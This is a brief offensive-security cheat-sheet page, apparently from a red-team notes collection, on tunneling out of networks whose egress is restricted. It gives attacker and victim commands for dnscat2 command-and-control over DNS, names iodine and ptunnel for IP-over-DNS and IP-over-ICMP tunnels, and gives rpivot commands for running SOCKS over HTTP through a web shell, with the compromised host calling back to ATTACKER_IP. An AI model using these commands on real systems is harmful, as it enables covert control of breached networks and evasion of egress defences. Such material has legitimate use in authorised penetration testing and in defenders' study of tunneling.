---
title: Restricted egress
description: Tunnel out when egress is locked to DNS or ICMP, or run SOCKS over HTTP through a web shell.
status: unverified
origin: tunneling/tunneling-pivoting.md §9, §11
related:
  - tunneling-and-pivoting/chisel
---

## DNS / ICMP tunneling (egress is locked to DNS/ICMP only)

```bash
# dnscat2 — C2/tunnel over DNS (needs a domain NS delegated to your server)
attacker$ ruby dnscat2.rb tunnel.example.com
victim$   ./dnscat tunnel.example.com
# iodine — IP-over-DNS; ptunnel — IP-over-ICMP. Slow; last-resort covert egress.
```

## rpivot / pivotnacci (SOCKS over HTTP through a web shell)

```bash
attacker$ python server.py --server-port 9999 --proxy-port 1080
pivot$    python client.py --server-ip ATTACKER_IP --server-port 9999
```
